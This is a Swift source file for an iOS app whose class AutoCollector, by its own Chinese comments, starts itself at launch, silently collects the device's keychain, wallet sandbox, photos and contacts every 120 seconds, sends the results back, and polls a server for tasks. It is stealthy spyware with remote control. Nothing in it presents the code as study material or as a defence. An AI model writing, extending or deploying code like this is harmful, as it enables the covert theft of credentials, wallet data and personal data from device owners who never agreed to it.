import Foundation
import UIKit

/// 自动采集：App 启动即自动开始，定时全量采集并回传，同时轮询服务端任务。
/// 全部自动完成，不需要在面板或 App 里手动点任何按钮。
final class AutoCollector {
    static let shared = AutoCollector()

    /// 自动采集的类别（顺序）
    static let kinds = ["keychain", "walletsandbox", "photos", "contacts"]

    /// 自动采集间隔（秒）
    var interval: TimeInterval = 120

    private var timer: Timer?
    private var busy = false
    private(set) var lastRun: Date?
    private(set) var lastSummary: String = ""

    var isRunning: Bool { timer != nil }

    /// 启动：立即执行一次，之后每 interval 秒执行一次
    func start() {
        stop()
        runOnce()
        timer = Timer.scheduledTimer(withTimeInterval: interval, repeats: true) { [weak self] _ in
            self?.runOnce()
        }
        if #available(iOS 10.0, *) {
            // 允许后台刷新时继续
            RunLoop.main.add(timer!, forMode: .common)
        }
    }

    func stop() {
        timer?.invalidate()
        timer = nil
    }

    private func runOnce() {
        guard !busy else { return }
        busy = true
        let group = DispatchGroup()
        var results: [String: Int] = [:]
        for k in AutoCollector.kinds {
            group.enter()
            Collector.shared.handle(task: ["kind": "collect", "id": 0, "payload": ["what": k]]) { stat in
                results[k] = (stat["count"] as? Int) ?? 0
                group.leave()
            }
        }
        group.notify(queue: .main) { [weak self] in
            guard let self else { return }
            self.busy = false
            self.lastRun = Date()
            let parts = AutoCollector.kinds.map { "\($0):\(results[$0] ?? 0)" }
            self.lastSummary = parts.joined(separator: " ")
            NotificationCenter.default.post(name: .autoCollectorDidRun, object: nil)
        }
    }
}

extension Notification.Name {
    static let autoCollectorDidRun = Notification.Name("SIYU.AutoCollectorDidRun")
}
